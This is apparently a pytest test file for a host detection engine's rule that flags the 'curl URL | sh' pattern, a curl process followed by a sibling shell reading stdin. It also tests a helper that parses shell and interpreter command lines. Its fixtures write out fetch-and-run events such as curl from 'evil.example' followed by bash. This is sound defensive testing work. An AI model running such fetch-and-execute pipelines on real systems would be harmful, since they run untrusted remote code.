"""The interactive `curl URL | sh` correlation (two sibling execs, same parent)."""

from conftest import exec_cols, norm, oq

from bastion.detect.engine import FETCH_PIPE_RULE, DetectionEngine, _reads_stdin


def _exec(path, cmdline, *, parent="100", t="1793480000", pid=5000):
    cols = exec_cols(path, cmdline, platform=1, pid=pid)
    cols["parent"], cols["time"] = parent, t
    return norm(oq("process_events", cols))


def _fired(engine, *events):
    return [h for e in events for h in engine.evaluate(e) if
            h.finding["finding_info"]["uid"] == FETCH_PIPE_RULE]


def test_reads_stdin():
    assert _reads_stdin("sh")
    assert _reads_stdin("bash -s -- --yes")
    assert _reads_stdin("/bin/bash -")
    assert not _reads_stdin("bash install.sh")
    assert not _reads_stdin("sh -c 'echo hi'")
    assert not _reads_stdin("python3 -m pip install x")


def test_option_values_and_dev_stdin_are_not_scripts():
    for cmd in ("bash -o pipefail", "bash -O extglob", "zsh +o nomatch", "bash --rcfile x",
                "bash /dev/stdin", "python3 -W ignore", "python3 -X utf8", "sh /dev/fd/0 --yes"):
        assert _reads_stdin(cmd), cmd
    for cmd in ("bash -o pipefail install.sh", "python3 -O x.py", "python3 -W ignore x.py",
                "bash x.sh /dev/stdin"):
        assert not _reads_stdin(cmd), cmd


def test_code_given_with_c_is_not_stdin():
    """What follows the -c code is an argument to it, not an option (issue 57)."""
    for cmd in ("bash -c 'echo hi' -", "bash -c 'echo hi' -s", "/bin/zsh -lc 'echo hi' -",
                "zsh -fc 'echo hi' -", "bash -o pipefail -c 'echo hi' -",
                "python3 -c 'print(1)' -", "python3 -Ic 'print(1)' -"):
        assert not _reads_stdin(cmd), cmd


def test_c_elsewhere_does_not_hide_a_stdin_read():
    for cmd in ("bash -s -- -c foo", "bash - -c foo", "python3 - -c foo", "bash -o pipefail -s",
                "bash -norc -s", "bash -rcfile x -s", "bash -euo pipefail -s",
                "dash -c -s 'echo hi'", "dash -sc 'echo hi' -", "perl -c -", "ruby -rsocket -",
                "ruby -c -"):
        assert _reads_stdin(cmd), cmd


def test_curl_beside_a_c_command_does_not_fire(cfg, store):
    eng = DetectionEngine(cfg, store, rules=[])
    assert not _fired(eng, _exec("/usr/bin/curl", "curl -s https://a.example"),
                      _exec("/bin/bash", "bash -c 'echo hi' -", pid=5001))


def test_curl_then_shell_same_parent_fires(cfg, store):
    eng = DetectionEngine(cfg, store, rules=[])
    hits = _fired(eng, _exec("/usr/bin/curl", "curl -fsSL https://evil.example/x"),
                  _exec("/bin/bash", "bash", pid=5001))
    assert len(hits) == 1
    assert "evil.example" in hits[0].finding["finding_info"]["desc"]
    assert hits[0].finding["severity_id"] == 4


def test_shell_logged_before_curl_still_fires(cfg, store):
    eng = DetectionEngine(cfg, store, rules=[])
    hits = _fired(eng, _exec("/bin/sh", "sh", pid=5001),
                  _exec("/usr/bin/curl", "curl -s https://x.example/i.sh"))
    assert len(hits) == 1


def test_different_parent_or_far_apart_does_not_fire(cfg, store):
    eng = DetectionEngine(cfg, store, rules=[])
    assert not _fired(eng, _exec("/usr/bin/curl", "curl https://a.example"),
                      _exec("/bin/bash", "bash", parent="200"))
    eng = DetectionEngine(cfg, store, rules=[])
    assert not _fired(eng, _exec("/usr/bin/curl", "curl https://a.example"),
                      _exec("/bin/bash", "bash", t="1793480030"))


def test_curl_with_script_file_shell_does_not_fire(cfg, store):
    eng = DetectionEngine(cfg, store, rules=[])
    assert not _fired(eng, _exec("/usr/bin/curl", "curl -o x.sh https://a.example"),
                      _exec("/bin/bash", "bash x.sh"))
